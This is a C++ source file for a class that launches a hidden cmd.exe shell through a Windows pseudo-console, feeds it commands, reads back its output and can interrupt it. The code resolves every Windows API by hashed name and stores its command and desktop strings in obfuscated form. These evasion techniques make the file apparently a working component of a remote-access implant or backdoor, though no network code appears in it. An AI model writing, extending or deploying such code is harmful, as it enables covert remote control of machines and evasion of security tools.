#include "pch.h"
#include "privileged_shell_process.h"

#include <algorithm>
#include <vector>

#include "api_resolver.h"
#include "diag_log.h"
#include "obfuscated_string.h"
#include "shell_process_launcher.h"

namespace {

using CloseHandleFn = decltype(&::CloseHandle);
using GetLastErrorFn = decltype(&::GetLastError);

constexpr rpc::api::ObfuscatedAscii kDesktopName{"Winsta0\\Default"};
constexpr rpc::api::ObfuscatedAscii kCommandLine{"cmd.exe /Q"};
constexpr rpc::api::ObfuscatedAscii kCommandProcessor{
    "C:\\Windows\\System32\\cmd.exe"};

void CloseIfValid(HANDLE& handle, CloseHandleFn closeHandle) {
    if (handle != NULL) {
        if (closeHandle != nullptr) {
            closeHandle(handle);
        }
        handle = NULL;
    }
}

DWORD CurrentLastError(GetLastErrorFn getLastError) {
    return getLastError != nullptr
        ? getLastError()
        : ERROR_PROC_NOT_FOUND;
}

}  // namespace

PrivilegedShellProcess::PrivilegedShellProcess(
    ShellProcessLauncher& launcher)
    : launcher_(launcher) {}

PrivilegedShellProcess::~PrivilegedShellProcess() {
    Stop();
}

bool PrivilegedShellProcess::Start() {
    Stop();
    lastError_ = ERROR_SUCCESS;

    const auto createPipe =
        rpc::api::Resolve<decltype(&CreatePipe)>(rpc::api::H_CreatePipe);
    const auto setHandleInformation =
        rpc::api::Resolve<decltype(&SetHandleInformation)>(
            rpc::api::H_SetHandleInformation);
    const auto getLastError =
        rpc::api::Resolve<decltype(&GetLastError)>(rpc::api::H_GetLastError);
    const auto closeHandle =
        rpc::api::Resolve<decltype(&CloseHandle)>(rpc::api::H_CloseHandle);
    const auto createPseudoConsole =
        rpc::api::Resolve<decltype(&CreatePseudoConsole)>(
            rpc::api::H_CreatePseudoConsole);
    const auto closePseudoConsole =
        rpc::api::Resolve<decltype(&ClosePseudoConsole)>(
            rpc::api::H_ClosePseudoConsole);
    const auto initializeAttributeList =
        rpc::api::Resolve<decltype(&InitializeProcThreadAttributeList)>(
            rpc::api::H_InitializeProcThreadAttributeList);
    const auto updateAttribute =
        rpc::api::Resolve<decltype(&UpdateProcThreadAttribute)>(
            rpc::api::H_UpdateProcThreadAttribute);
    const auto deleteAttributeList =
        rpc::api::Resolve<decltype(&DeleteProcThreadAttributeList)>(
            rpc::api::H_DeleteProcThreadAttributeList);
    if (createPipe == nullptr ||
        setHandleInformation == nullptr ||
        getLastError == nullptr ||
        closeHandle == nullptr ||
        createPseudoConsole == nullptr ||
        closePseudoConsole == nullptr ||
        initializeAttributeList == nullptr ||
        updateAttribute == nullptr ||
        deleteAttributeList == nullptr) {
        lastError_ = ERROR_PROC_NOT_FOUND;
        return false;
    }

    SECURITY_ATTRIBUTES securityAttributes{};
    securityAttributes.nLength = sizeof(securityAttributes);
    securityAttributes.bInheritHandle = TRUE;

    HANDLE pseudoInputRead = NULL;
    HANDLE pseudoOutputWrite = NULL;
    if (!createPipe(
            &stdoutRead_,
            &pseudoOutputWrite,
            &securityAttributes,
            0)) {
        lastError_ = CurrentLastError(getLastError);
        return false;
    }
    setHandleInformation(stdoutRead_, HANDLE_FLAG_INHERIT, 0);

    if (!createPipe(
            &pseudoInputRead,
            &stdinWrite_,
            &securityAttributes,
            0)) {
        lastError_ = CurrentLastError(getLastError);
        Reset();
        return false;
    }
    setHandleInformation(stdinWrite_, HANDLE_FLAG_INHERIT, 0);

    const HRESULT pseudoResult = createPseudoConsole(
            COORD{120, 32},
            pseudoInputRead,
            pseudoOutputWrite,
            0,
            &pseudoConsole_);
    if (FAILED(pseudoResult)) {
        DEBUG_OUTPUT(
            "[AGENT] CreatePseudoConsole failed hr=0x",
            static_cast<unsigned int>(pseudoResult),
            '\n');
        lastError_ = ERROR_INVALID_FUNCTION;
        CloseIfValid(pseudoInputRead, closeHandle);
        CloseIfValid(pseudoOutputWrite, closeHandle);
        Reset();
        return false;
    }
    CloseIfValid(pseudoInputRead, closeHandle);
    CloseIfValid(pseudoOutputWrite, closeHandle);

    SIZE_T attributeBytes = 0;
    initializeAttributeList(nullptr, 1, 0, &attributeBytes);
    std::vector<BYTE> attributeStorage(attributeBytes);
    LPPROC_THREAD_ATTRIBUTE_LIST attributeList =
        reinterpret_cast<LPPROC_THREAD_ATTRIBUTE_LIST>(
            attributeStorage.data());
    const bool initialized =
        attributeBytes != 0 &&
        initializeAttributeList(attributeList, 1, 0, &attributeBytes);
    if (!initialized ||
        !updateAttribute(
            attributeList,
            0,
            PROC_THREAD_ATTRIBUTE_PSEUDOCONSOLE,
            pseudoConsole_,
            sizeof(pseudoConsole_),
            nullptr,
            nullptr)) {
        lastError_ = CurrentLastError(getLastError);
        DEBUG_OUTPUT(
            "[AGENT] ProcThreadAttribute pseudoconsole failed error=",
            lastError_,
            " initialized=",
            initialized ? 1 : 0,
            '\n');
        if (initialized) {
            deleteAttributeList(attributeList);
        }
        Reset();
        return false;
    }

    STARTUPINFOEXW startupInfo{};
    startupInfo.StartupInfo.cb = sizeof(startupInfo);
    // Null standard handles make Windows initialize them from this ConPTY.
    // Otherwise a host with redirected stdin/stdout can leak those handles into
    // the shell, bypassing the session input and output channels entirely.
    startupInfo.StartupInfo.dwFlags = STARTF_USESHOWWINDOW | STARTF_USESTDHANDLES;
    startupInfo.StartupInfo.wShowWindow = SW_HIDE;
    startupInfo.lpAttributeList = attributeList;
    std::wstring desktopName =
        rpc::api::DecodeWideString(kDesktopName);
    std::wstring commandLine =
        rpc::api::DecodeWideString(kCommandLine);
    std::wstring commandProcessor =
        rpc::api::DecodeWideString(kCommandProcessor);
    startupInfo.StartupInfo.lpDesktop = desktopName.data();

    const ShellLaunchResult launch = launcher_.Launch({
        commandProcessor.c_str(),
        commandLine.data(),
        &startupInfo.StartupInfo,
        &processInfo_,
        EXTENDED_STARTUPINFO_PRESENT | CREATE_UNICODE_ENVIRONMENT});
    deleteAttributeList(attributeList);
    if (!launch.succeeded) {
        lastError_ = launch.win32Error;
        DEBUG_OUTPUT(
            "[AGENT] CreateProcess failed with error code: ",
            lastError_,
            '\n');
        Reset();
        return false;
    }

    CloseIfValid(processInfo_.hThread, closeHandle);
    return true;
}

bool PrivilegedShellProcess::IsRunning(DWORD* exitCode) const {
    if (processInfo_.hProcess == NULL) {
        return false;
    }
    const auto waitForSingleObject =
        rpc::api::Resolve<decltype(&WaitForSingleObject)>(
            rpc::api::H_WaitForSingleObject);
    const auto getExitCodeProcess =
        rpc::api::Resolve<decltype(&GetExitCodeProcess)>(
            rpc::api::H_GetExitCodeProcess);
    if (waitForSingleObject == nullptr || getExitCodeProcess == nullptr) {
        return false;
    }

    const DWORD wait = waitForSingleObject(processInfo_.hProcess, 0);
    if (wait == WAIT_TIMEOUT) {
        return true;
    }
    if (wait == WAIT_OBJECT_0 && exitCode != nullptr) {
        (void)getExitCodeProcess(processInfo_.hProcess, exitCode);
    }
    return false;
}

bool PrivilegedShellProcess::ExitCode(DWORD& exitCode) const {
    if (processInfo_.hProcess == NULL) {
        return false;
    }
    const auto getExitCodeProcess =
        rpc::api::Resolve<decltype(&GetExitCodeProcess)>(
            rpc::api::H_GetExitCodeProcess);
    return getExitCodeProcess != nullptr &&
        getExitCodeProcess(processInfo_.hProcess, &exitCode) != FALSE;
}

bool PrivilegedShellProcess::WriteLine(std::string_view text) {
    const auto writeFile =
        rpc::api::Resolve<decltype(&WriteFile)>(rpc::api::H_WriteFile);
    const auto getLastError =
        rpc::api::Resolve<decltype(&GetLastError)>(rpc::api::H_GetLastError);
    if (writeFile == nullptr || getLastError == nullptr) {
        lastError_ = ERROR_PROC_NOT_FOUND;
        return false;
    }

    AcquireSRWLockExclusive(&stdinLock_);
    if (stdinWrite_ == NULL) {
        ReleaseSRWLockExclusive(&stdinLock_);
        lastError_ = ERROR_BROKEN_PIPE;
        return false;
    }

    std::string line(text);
    line += "\r\n";
    std::size_t offset = 0;
    while (offset < line.size()) {
        DWORD written = 0;
        const DWORD remaining = static_cast<DWORD>(line.size() - offset);
        if (!writeFile(
                stdinWrite_,
                line.data() + offset,
                remaining,
                &written,
                nullptr) ||
            written == 0) {
            lastError_ = CurrentLastError(getLastError);
            ReleaseSRWLockExclusive(&stdinLock_);
            return false;
        }
        offset += written;
    }
    ReleaseSRWLockExclusive(&stdinLock_);
    return true;
}

bool PrivilegedShellProcess::Interrupt() {
    const auto writeFile =
        rpc::api::Resolve<decltype(&WriteFile)>(rpc::api::H_WriteFile);
    const auto getLastError =
        rpc::api::Resolve<decltype(&GetLastError)>(rpc::api::H_GetLastError);
    if (writeFile == nullptr || getLastError == nullptr) {
        lastError_ = ERROR_PROC_NOT_FOUND;
        return false;
    }

    AcquireSRWLockExclusive(&stdinLock_);
    if (stdinWrite_ == NULL) {
        ReleaseSRWLockExclusive(&stdinLock_);
        lastError_ = ERROR_BROKEN_PIPE;
        return false;
    }

    constexpr char kInterrupt = 0x03;
    DWORD written = 0;
    if (!writeFile(
            stdinWrite_,
            &kInterrupt,
            1,
            &written,
            nullptr) ||
        written != 1) {
        lastError_ = CurrentLastError(getLastError);
        ReleaseSRWLockExclusive(&stdinLock_);
        return false;
    }
    ReleaseSRWLockExclusive(&stdinLock_);
    return true;
}

ShellReadResult PrivilegedShellProcess::Read(
    std::string& bytes,
    DWORD maximumBytes) {
    if (stdoutRead_ == NULL) {
        lastError_ = ERROR_BROKEN_PIPE;
        return ShellReadResult::Closed;
    }

    const auto peekNamedPipe =
        rpc::api::Resolve<decltype(&PeekNamedPipe)>(rpc::api::H_PeekNamedPipe);
    const auto readFile =
        rpc::api::Resolve<decltype(&ReadFile)>(rpc::api::H_ReadFile);
    const auto getLastError =
        rpc::api::Resolve<decltype(&GetLastError)>(rpc::api::H_GetLastError);
    if (peekNamedPipe == nullptr ||
        readFile == nullptr ||
        getLastError == nullptr) {
        lastError_ = ERROR_PROC_NOT_FOUND;
        return ShellReadResult::Error;
    }

    DWORD available = 0;
    if (!peekNamedPipe(
            stdoutRead_,
            nullptr,
            0,
            nullptr,
            &available,
            nullptr)) {
        lastError_ = CurrentLastError(getLastError);
        return lastError_ == ERROR_BROKEN_PIPE
            ? ShellReadResult::Closed
            : ShellReadResult::Error;
    }
    if (available == 0) {
        return ShellReadResult::NoData;
    }

    const DWORD size = (std::min)(available, maximumBytes);
    std::string chunk(size, '\0');
    DWORD read = 0;
    if (!readFile(
            stdoutRead_,
            chunk.data(),
            size,
            &read,
            nullptr)) {
        lastError_ = CurrentLastError(getLastError);
        return lastError_ == ERROR_BROKEN_PIPE
            ? ShellReadResult::Closed
            : ShellReadResult::Error;
    }
    chunk.resize(read);
    bytes.append(chunk);
    return read == 0 ? ShellReadResult::NoData : ShellReadResult::Data;
}

DWORD PrivilegedShellProcess::LastErrorValue() const {
    return lastError_;
}

void PrivilegedShellProcess::Stop() {
    const auto terminateProcess =
        rpc::api::Resolve<decltype(&TerminateProcess)>(
            rpc::api::H_TerminateProcess);
    const auto waitForSingleObject =
        rpc::api::Resolve<decltype(&WaitForSingleObject)>(
            rpc::api::H_WaitForSingleObject);
    if (processInfo_.hProcess != NULL) {
        if (terminateProcess != nullptr) {
            terminateProcess(processInfo_.hProcess, 0);
        }
        if (waitForSingleObject != nullptr) {
            waitForSingleObject(processInfo_.hProcess, 2000);
        }
    }
    Reset();
}

void PrivilegedShellProcess::Reset() {
    const auto closeHandle =
        rpc::api::Resolve<decltype(&CloseHandle)>(rpc::api::H_CloseHandle);
    // This shutdown discards remaining output. Close the reader first so an
    // older ConPTY cannot wait for its final frame to be drained on this thread.
    CloseIfValid(stdoutRead_, closeHandle);
    if (pseudoConsole_ != nullptr) {
        const auto closePseudoConsole =
            rpc::api::Resolve<decltype(&ClosePseudoConsole)>(
                rpc::api::H_ClosePseudoConsole);
        if (closePseudoConsole != nullptr) {
            closePseudoConsole(pseudoConsole_);
        }
        pseudoConsole_ = nullptr;
    }
    CloseIfValid(stdinWrite_, closeHandle);
    CloseIfValid(stdinRead_, closeHandle);
    CloseIfValid(stdoutWrite_, closeHandle);
    CloseIfValid(processInfo_.hProcess, closeHandle);
    CloseIfValid(processInfo_.hThread, closeHandle);
    ZeroMemory(&processInfo_, sizeof(processInfo_));
}
